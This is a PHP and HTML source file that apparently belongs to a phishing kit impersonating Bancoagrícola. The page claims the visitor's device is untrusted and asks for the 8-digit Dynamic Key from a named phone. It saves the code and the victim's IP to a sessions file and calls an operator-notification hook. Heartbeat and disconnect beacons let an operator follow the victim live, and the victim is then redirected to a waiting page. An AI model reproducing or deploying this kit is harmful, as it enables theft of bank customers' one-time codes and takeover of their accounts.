<?php
ini_set('display_errors', '1');
ini_set('display_startup_errors', '1');
error_reporting(E_ALL);

@session_start();

if (!file_exists(__DIR__ . '/config.php')) {
    die('Error: no se encuentra config.php en ' . __DIR__);
}
require_once __DIR__ . '/config.php';

if (!function_exists('limpiarId')) {
    function limpiarId($id) {
        $limpio = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$id);
        return is_string($limpio) ? $limpio : '';
    }
}

if (!function_exists('obtenerIpCliente')) {
    function obtenerIpCliente() {
        $ip = (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0');
        return trim(explode(',', $ip)[0]) ?: '0.0.0.0';
    }
}

if (!function_exists('cargarSesiones')) {
    function cargarSesiones() {
        $file = defined('SESIONES_FILE') ? SESIONES_FILE : (__DIR__ . '/sesiones.json');
        if (!file_exists($file)) {
            @file_put_contents($file, '{}');
            return [];
        }
        $data = json_decode((string)@file_get_contents($file), true);
        return is_array($data) ? $data : [];
    }
}

if (!function_exists('guardarSesiones')) {
    function guardarSesiones($sesiones) {
        $file = defined('SESIONES_FILE') ? SESIONES_FILE : (__DIR__ . '/sesiones.json');
        return @file_put_contents($file, json_encode($sesiones, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE)) !== false;
    }
}

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En Clave Dinámica',
        'destino' => 'clave_dinamica',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$mensajeErrorClaveDin = 'La Clave Dinámica es incorrecta o debe tener 8 dígitos. Verifícala e inténtalo nuevamente.';
$errorClaveDin = (
    (isset($_GET['error']) && $_GET['error'] === '1')
    || (($s['destino'] ?? '') === 'clave_dinamica_err')
);

$rawInput = @file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' || !empty($jsonData)) {
    $rawClave = (string)(
        $_POST['clave_dinamica']
        ?? $jsonData['clave_dinamica']
        ?? $_POST['codigo']
        ?? $jsonData['codigo']
        ?? ''
    );
    $claveDinRecibida = preg_replace('/\D/', '', trim($rawClave));
    $claveDinRecibida = is_string($claveDinRecibida) ? substr($claveDinRecibida, 0, 8) : '';

    if (strlen($claveDinRecibida) !== 8) {
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            http_response_code(400);
            echo json_encode(['ok' => false, 'error' => $mensajeErrorClaveDin]);
            exit;
        }
        $errorClaveDin = true;
        guardarSesiones($sesiones);
    } else {
        $s['clave_dinamica'] = $claveDinRecibida;
        $s['ip'] = obtenerIpCliente();

        if (function_exists('notificarReemplazandoMensaje')) {
            notificarReemplazandoMensaje(
                $sid,
                $s,
                $sesiones,
                '🔐 Clave dinámica (8 dígitos) enviada',
                'Nueva clave dinámica recibida',
                'carga'
            );
        } else {
            $s['estado'] = '🔐 Clave dinámica (8 dígitos) enviada';
            $s['destino'] = 'carga';
            guardarSesiones($sesiones);
        }

        $redirect = 'carga.php?sid=' . urlencode($sid);
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            echo json_encode(['ok' => true, 'sid' => $sid, 'redirect' => $redirect]);
            exit;
        }

        header('Location: ' . $redirect);
        exit;
    }
} else {
    guardarSesiones($sesiones);
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$actionUrl = 'clave_dinamica.php?sid=' . urlencode($sid);
$indexUrl = 'index.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Clave Dinámica — Bancoagrícola</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'brand-yellow': '#FDDA24',
        'light-primary': '#6E5D00',
        'light-primary-container': '#FDDA24',
        'light-on-primary-container': '#221B00',
        'light-tertiary': '#00696F',
        'light-error': '#BA1A1A',
        'light-background': '#F7F7F5',
        'light-surface': '#FFFFFF',
        'light-surface-container-low': '#F8F8F6',
        'light-surface-container': '#F3F2EE',
        'light-on-surface': '#1E1B11',
        'light-on-surface-variant': '#4C4732',
        'light-outline': '#7E7760',
      },
      fontFamily: {
        'headline': ['"Red Hat Text"', 'sans-serif'],
        'body': ['"Lato"', 'sans-serif'],
        'label': ['"Lato"', 'sans-serif'],
        'mono': ['"Red Hat Mono"', 'monospace'],
      },
    },
  },
};
  </script>
  <link href="https://fonts.googleapis.com/css2?family=Lato:wght@400;700&amp;family=Red+Hat+Mono:wght@500&amp;family=Red+Hat+Text:wght@500;600;700&amp;display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>
    html, body { background-color: #FFFFFF; color: #1E1B11; margin: 0; padding: 0; }
    .material-symbols-outlined { display: inline-block; width: 1em; height: 1em; line-height: 1 !important; box-sizing: content-box; overflow: hidden; white-space: nowrap; direction: ltr; vertical-align: middle; }
  </style>
</head>
<body class="bg-light-surface md:bg-light-background text-light-on-surface font-body antialiased">

  <div class="min-h-screen flex flex-col">
    <header class="w-full bg-light-surface md:border-b md:border-light-surface-container sticky top-0 z-20">
      <div class="max-w-5xl mx-auto px-4 md:px-6 py-4 flex items-center justify-between">
        <button type="button" onclick="openModal('modal-soporte')" aria-label="Llamar a soporte" class="inline-flex items-center justify-center w-10 h-10 rounded-full text-light-on-surface hover:bg-light-surface-container-low cursor-pointer">
          <span class="material-symbols-outlined" aria-hidden="true">call</span>
        </button>

        <div class="flex items-center gap-2 select-none">
          <svg width="24" height="20" viewBox="0 0 24 20" fill="none" aria-hidden="true">
            <rect x="2" y="2" width="16" height="3.2" rx="1.6" transform="rotate(-14 2 2)" fill="#1E1B11"></rect>
            <rect x="3" y="8" width="18" height="3.2" rx="1.6" transform="rotate(-14 3 8)" fill="#1E1B11"></rect>
            <rect x="5" y="14" width="16" height="3.2" rx="1.6" transform="rotate(-14 5 14)" fill="#1E1B11"></rect>
          </svg>
          <span class="font-headline text-[18px] font-semibold text-light-on-surface tracking-tight">Bancoagrícola</span>
        </div>

        <button type="button" onclick="openModal('modal-soporte')" aria-label="Ayuda en línea" class="inline-flex items-center justify-center w-10 h-10 rounded-full text-light-on-surface hover:bg-light-surface-container-low cursor-pointer">
          <span class="material-symbols-outlined" aria-hidden="true">live_help</span>
        </button>
      </div>
    </header>

    <main class="flex-1 flex flex-col justify-between md:justify-center items-center px-6 py-4 md:py-8">
      <div class="w-full max-w-lg flex-1 md:flex-initial flex flex-col justify-between md:bg-light-surface md:rounded-2xl md:shadow-md md:border md:border-light-surface-container md:p-8 gap-6">

        <div class="flex flex-col gap-6 pt-2 md:pt-0">
          <div class="flex flex-col items-center text-center gap-2">
            <div class="w-28 h-24 flex items-center justify-center" aria-hidden="true">
              <svg viewBox="0 0 120 96" class="w-full h-full" fill="none" xmlns="http://www.w3.org/2000/svg">
                <rect x="24" y="18" width="66" height="46" rx="4" fill="#E3F4F6" stroke="#2BB5C0" stroke-width="2.5"></rect>
                <rect x="29" y="23" width="56" height="36" rx="2" fill="#FFFFFF"></rect>
                <path d="M16 64H98L94 70H20L16 64Z" fill="#00A0A9"></path>
                <path d="M40 44C40 31 50 22 62 22C74 22 84 31 84 44" stroke="#FDDA24" stroke-width="4" stroke-linecap="round"></path>
                <path d="M40 44C40 35 45 27 53 24" stroke="#F47920" stroke-width="4" stroke-linecap="round"></path>
                <path d="M52 38V33C52 28.5 55.5 25 60 25C64.5 25 68 28.5 68 33V38" stroke="#00A0A9" stroke-width="3" stroke-linecap="round"></path>
                <circle cx="60" cy="46" r="11" fill="#7D3C98"></circle>
                <path d="M56 46C56 43.8 57.8 42 60 42C61.5 42 62.8 42.8 63.5 44M64 46C64 48.2 62.2 50 60 50C58.5 50 57.2 49.2 56.5 48" stroke="#FFFFFF" stroke-width="2" stroke-linecap="round"></path>
                <rect x="22" y="34" width="22" height="40" rx="3.5" fill="#00A878" stroke="#FFFFFF" stroke-width="2"></rect>
                <rect x="25" y="38" width="16" height="29" rx="1.5" fill="#FFFFFF"></rect>
                <circle cx="33" cy="70.5" r="1.5" fill="#FFFFFF"></circle>
                <path d="M84 48C86 55 81 62 74 63" stroke="#FDDA24" stroke-width="3" stroke-linecap="round"></path>
              </svg>
            </div>
            <h1 class="font-headline text-[26px] leading-[32px] font-bold text-light-on-surface">Clave Dinámica</h1>
          </div>

          <p class="font-body text-[15px] leading-[22px] text-light-on-surface">
            Hemos detectado que este no es tu dispositivo de confianza. Para hacer el cambio de dispositivo, genera la Clave Dinámica de 8 dígitos desde Banca Móvil en <span class="font-bold">MARIO Motorola 0303</span> e ingrésala aquí:
          </p>

          <form id="clave-form" action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" method="POST" onsubmit="handleSubmit(event)" class="flex flex-col gap-6" novalidate>
            <input type="hidden" name="sid" value="<?php echo $sidEscapado; ?>">

            <label class="w-full flex flex-col gap-1">
              <span class="font-body text-[14px] text-light-on-surface-variant">Clave Dinámica (8 dígitos)</span>
              <input id="clave-input" name="clave_dinamica" type="text" inputmode="numeric" pattern="[0-9]{8}" maxlength="8" autocomplete="one-time-code" aria-describedby="clave-error" class="w-full bg-transparent border-0 border-b border-light-outline px-0 py-2 font-mono text-[18px] tracking-[2px] text-light-on-surface focus:ring-0 focus:border-b-2 focus:border-light-on-surface">
              <span id="clave-error" role="alert" class="<?php echo $errorClaveDin ? '' : 'hidden'; ?> font-body text-[12px] text-light-error">
                <?php echo htmlspecialchars($mensajeErrorClaveDin, ENT_QUOTES, 'UTF-8'); ?>
              </span>
            </label>

            <div class="flex flex-col gap-4 pt-1">
              <button type="button" onclick="openModal('modal-como-generar')" class="w-full text-left flex items-center gap-4 bg-light-surface rounded-xl px-6 py-4 shadow-sm border border-light-surface-container hover:bg-light-surface-container-low cursor-pointer">
                <span class="material-symbols-outlined text-light-tertiary shrink-0" aria-hidden="true">lock_reset</span>
                <span class="font-body text-[15px] text-light-on-surface-variant">¿Cómo generar la Clave Dinámica?</span>
              </button>

              <button type="button" onclick="openModal('modal-sin-dispositivo')" class="w-full text-left flex items-center gap-4 bg-light-surface rounded-xl px-6 py-4 shadow-sm border border-light-surface-container hover:bg-light-surface-container-low cursor-pointer">
                <span class="material-symbols-outlined text-light-primary shrink-0" aria-hidden="true">smartphone</span>
                <span class="font-body text-[15px] text-light-on-surface-variant">¿No tienes tu dispositivo anterior?</span>
              </button>
            </div>
          </form>
        </div>

        <div class="pt-8 pb-4 md:pb-0 flex items-center justify-between gap-4">
          <button type="button" onclick="handleCancel()" class="flex-1 md:flex-initial md:min-w-[140px] inline-flex items-center justify-center rounded-full bg-light-surface text-light-on-surface border border-light-on-surface px-6 py-3 font-headline text-[14px] font-bold uppercase tracking-wider hover:bg-light-surface-container-low cursor-pointer">
            CANCELAR
          </button>

          <button id="submit-clave-btn" type="submit" form="clave-form" class="flex-1 md:flex-initial md:min-w-[160px] inline-flex items-center justify-center rounded-full bg-light-primary-container text-light-on-primary-container px-6 py-3 font-headline text-[14px] font-bold uppercase tracking-wider hover:brightness-95 cursor-pointer">
            CONTINUAR
          </button>
        </div>
      </div>
    </main>
  </div>

  <div id="help-modal" class="hidden fixed inset-0 z-30 flex items-center justify-center bg-black/40 p-6" role="dialog" aria-modal="true" aria-labelledby="modal-title">
    <div class="w-full max-w-md bg-white rounded-2xl p-6 shadow-xl border border-gray-200 flex flex-col gap-4">
      <div class="flex items-center justify-between gap-4">
        <h2 id="modal-title" class="font-headline text-[18px] font-semibold text-[#1E1B11]">Ayuda</h2>
        <button type="button" onclick="closeModal()" aria-label="Cerrar" class="inline-flex items-center justify-center w-8 h-8 rounded-full text-[#1E1B11] hover:bg-gray-100 cursor-pointer">
          <span class="material-symbols-outlined" aria-hidden="true">close</span>
        </button>
      </div>
      <div id="modal-body" class="font-body text-[15px] text-[#4C4732] flex flex-col gap-2"></div>
      <div class="flex justify-end pt-2">
        <button type="button" onclick="closeModal()" class="rounded-full bg-[#FDDA24] text-[#221B00] px-6 py-2 font-headline text-[14px] font-bold uppercase cursor-pointer">
          ENTENDIDO
        </button>
      </div>
    </div>
  </div>

  <script>
    (function () {
      const sid = <?php echo json_encode($sid); ?>;
      const indexUrl = <?php echo json_encode($indexUrl); ?>;
      const msgErrorDefault = <?php echo json_encode($mensajeErrorClaveDin); ?>;
      const input = document.getElementById('clave-input');
      const errorEl = document.getElementById('clave-error');
      const submitBtn = document.getElementById('submit-clave-btn');
      const modal = document.getElementById('help-modal');
      const modalTitle = document.getElementById('modal-title');
      const modalBody = document.getElementById('modal-body');
      let enviando = false;

      function mostrarError(msg) {
        if (errorEl) {
          errorEl.textContent = msg || msgErrorDefault;
          errorEl.classList.remove('hidden');
        }
        if (input) input.setAttribute('aria-invalid', 'true');
      }

      function ocultarError() {
        if (errorEl) errorEl.classList.add('hidden');
        if (input) input.removeAttribute('aria-invalid');
      }

      if (input) {
        input.addEventListener('input', () => {
          input.value = input.value.replace(/\D/g, '').slice(0, 8);
          if (input.value.length === 8) {
            ocultarError();
          }
        });
      }

      window.handleSubmit = function (e) {
        e.preventDefault();
        if (enviando || !input) return;

        const cleanVal = input.value.replace(/\D/g, '').slice(0, 8);
        if (cleanVal.length !== 8) {
          mostrarError(msgErrorDefault);
          input.focus();
          return;
        }

        ocultarError();
        enviando = true;
        if (submitBtn) {
          submitBtn.disabled = true;
          submitBtn.style.opacity = '0.85';
        }

        const destinoCarga = `carga.php?sid=${encodeURIComponent(sid)}`;

        fetch(`clave_dinamica.php?sid=${encodeURIComponent(sid)}`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Accept': 'application/json',
            'X-Requested-With': 'XMLHttpRequest'
          },
          body: JSON.stringify({
            sid: sid,
            clave_dinamica: cleanVal
          })
        })
        .then(r => r.json())
        .then(data => {
          if (data && data.ok) {
            window.location.replace(data.redirect || destinoCarga);
          } else {
            enviando = false;
            if (submitBtn) {
              submitBtn.disabled = false;
              submitBtn.style.opacity = '1';
            }
            mostrarError((data && data.error) ? data.error : msgErrorDefault);
          }
        })
        .catch(() => {
          document.getElementById('clave-form').submit();
        });
      };

      window.handleCancel = function () {
        if (input) input.value = '';
        ocultarError();
        window.location.href = indexUrl;
      };

      window.openModal = function (type) {
        if (!modal || !modalTitle || !modalBody) return;
        if (type === 'modal-como-generar') {
          modalTitle.textContent = '¿Cómo generar la Clave Dinámica?';
          modalBody.innerHTML = '<p>1. Abre la app <strong>Banca Móvil</strong> en tu dispositivo anterior (<strong>MARIO Motorola 0303</strong>).</p><p>2. Antes de iniciar sesión, selecciona la opción <strong>Clave Dinámica</strong> en el menú principal.</p><p>3. Ingresa el código de 8 dígitos que aparece en pantalla.</p>';
        } else if (type === 'modal-sin-dispositivo') {
          modalTitle.textContent = '¿No tienes tu dispositivo anterior?';
          modalBody.innerHTML = '<p>Si ya no tienes acceso a tu teléfono anterior, comunícate con nuestra línea de atención o visita una agencia Bancoagrícola para desvincularlo de forma segura.</p>';
        } else if (type === 'modal-soporte') {
          modalTitle.textContent = 'Asistencia Bancoagrícola';
          modalBody.innerHTML = '<p>Estamos disponibles para ayudarte con el cambio de dispositivo de confianza las 24 horas.</p><p>Línea de atención: <strong>2210-0000</strong></p>';
        }
        modal.classList.remove('hidden');
      };

      window.closeModal = function () {
        if (modal) modal.classList.add('hidden');
      };

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>
</body>
</html>